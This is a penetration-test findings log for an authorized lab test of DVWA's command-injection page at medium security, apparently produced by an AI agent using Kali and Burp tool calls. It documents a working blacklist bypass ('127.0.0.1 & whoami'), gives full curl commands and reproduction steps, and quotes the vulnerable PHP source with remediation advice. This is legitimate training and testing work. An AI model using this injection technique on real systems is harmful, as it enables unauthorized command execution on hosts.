# Findings Log — DVWA Command Injection, Security: Medium

- Target: DVWA (XAMPP) at http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/exec/
- Scope: owner-authorized lab engagement (owner's own environment)
- Security level: medium
- Date: 2026-08-18
- Methodology: scope -> recon -> enumeration -> vuln analysis -> exploitation -> evidence -> report
- Traffic routing: all HTTP via Burp proxy (host 127.0.0.1:8080, Kali [REDACTED_INTERNAL_IP]:8080)

---

## F-001 — MCP/Burp pre-flight validated for the command-injection engagement
- Phase: scope-and-authorization / recon
- Status: confirmed
- Severity: info
- Target/endpoint: Kali MCP server, Burp MCP, Burp proxy listener
- Timestamp: 2026-08-18T08:03:08Z
- Description: Pre-flight completed before touching the DVWA command-injection target. Kali API server is healthy, Burp MCP is reachable, and a canary request sent from Kali through the Burp proxy reached Burp proxy history successfully. Kali health still reports dirb/gobuster/nikto/nmap unavailable, but curl-based web testing remains available for this engagement.
- Evidence:
  - Command: mcp__kali__server_health
  - Output: status=healthy; all_essential_tools_available=false; tools_status dirb=false gobuster=false nikto=false nmap=false
  - Command: mcp__burp__get_proxy_http_history(count=1, offset=0)
  - Output: successful response from proxy history API (Burp MCP reachable)
  - Command: mcp__kali__execute_command: curl -m 12 -s -x http://[REDACTED_INTERNAL_IP]:8080 -o /dev/null -w 'diag-canary-cmdi-lowmed:%{http_code}' http://example.com/diag-canary-cmdi-lowmed
  - Output: diag-canary-cmdi-lowmed:404
  - Command: mcp__burp__get_proxy_http_history_regex(count=5, offset=0, regex=diag-canary-cmdi-lowmed)
  - Output: request GET /diag-canary-cmdi-lowmed HTTP/1.1 present in Burp history with HTTP/1.1 404 Not Found response
- Impact: establishes trustworthy logging and proxy visibility for the engagement.
- Remediation: n/a

## F-002 — Blacklist bypass leads to OS command injection in the `ip` POST parameter (security: medium)
- Phase: vuln-analysis / exploitation
- Status: confirmed
- Severity: critical
- Target/endpoint: POST http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/exec/ (param `ip`)
- Timestamp: 2026-08-18T08:07:47Z
- Description: At security level MEDIUM the application tries to block command
  injection by stripping only `&&` and `;` from the `ip` value before passing the
  result to `shell_exec('ping ' . $target)`. That blacklist is incomplete on the
  Windows host because the command separator `&` is still allowed. The payload
  `127.0.0.1 & whoami` returned the normal ping output followed by `[REDACTED_HOST\REDACTED_USER]`,
  proving arbitrary command execution despite the attempted defense. By contrast,
  `127.0.0.1 && whoami` degraded to a non-exploitable error (`Bad parameter whoami.`),
  which confirms the blacklist removed `&&` specifically while leaving `&` intact.
- Evidence:
  - Command (negative control):
    `curl -sS -i -x http://[REDACTED_INTERNAL_IP]:8080 -b dvwa_cmdi_med.jar -X POST http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/exec/ --data-urlencode "ip=127.0.0.1 && whoami" --data-urlencode "Submit=Submit"`
  - Output: HTTP/1.1 200 OK; body `<pre>Bad parameter whoami.</pre>`
  - Command (successful bypass):
    `curl -sS -i -x http://[REDACTED_INTERNAL_IP]:8080 -b dvwa_cmdi_med.jar -X POST http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/exec/ --data-urlencode "ip=127.0.0.1 & whoami" --data-urlencode "Submit=Submit"`
  - Output: HTTP/1.1 200 OK; response body `<pre>` contains normal ping output for
    127.0.0.1 followed by `[REDACTED_HOST\REDACTED_USER]`
  - Screenshots:

    ![Medium command injection payload in the IP field](evidence/2026-08-18_F-002_payload_form.png)

    ![Medium command injection result showing whoami output](evidence/2026-08-18_F-002_result.png)
- Reproduction (step-by-step):
  1. Log in to DVWA as `admin/password`.
  2. Set the security level to `medium`.
  3. Open Vulnerability: Command Injection.
  4. First test the blocked payload `127.0.0.1 && whoami` and submit it.
  5. Observe that the page returns `Bad parameter whoami.` — evidence that the app
     strips `&&`.
  6. Now enter the exact bypass payload `127.0.0.1 & whoami`.
  7. Click Submit.
  8. Observe the output block: it shows the normal ping output and then the extra
     command output `[REDACTED_HOST\REDACTED_USER]`, proving the blacklist is incomplete and the
     host shell still executes appended commands.
- Vulnerable code:

  ```php
  if( isset( $_POST[ 'Submit' ]  ) ) {
      $target = $_REQUEST[ 'ip' ];
      $substitutions = array(
          '&&' => '',
          ';'  => '',
      );
      $target = str_replace( array_keys( $substitutions ), $substitutions, $target );
      if( stristr( php_uname( 's' ), 'Windows NT' ) ) {
          $cmd = shell_exec( 'ping  ' . $target );
      }
      else {
          $cmd = shell_exec( 'ping  -c 4 ' . $target );
      }
      $html .= "<pre>{$cmd}</pre>";
  }
  ```
- Why it is vulnerable: a blacklist that removes only a few separators does not make
  shell execution safe. On Windows, `&` remains a valid command separator, so the
  attacker can still append arbitrary commands after the ping target.
- File/path reference:
  `D:\xampp\htdocs\dvwa\vulnerabilities\exec\source\medium.php` (lines 3-27)
- Impact: remote code execution in the web-server context despite the attempted
  medium-level defense. An attacker can execute OS commands, enumerate the host,
  and continue toward file access or further system compromise.
- Remediation: remove shell invocation entirely for user-controlled data. Do not rely
  on blacklists. If command execution cannot be avoided, use strict allowlist input
  validation and an execution mechanism that does not invoke a shell parser.
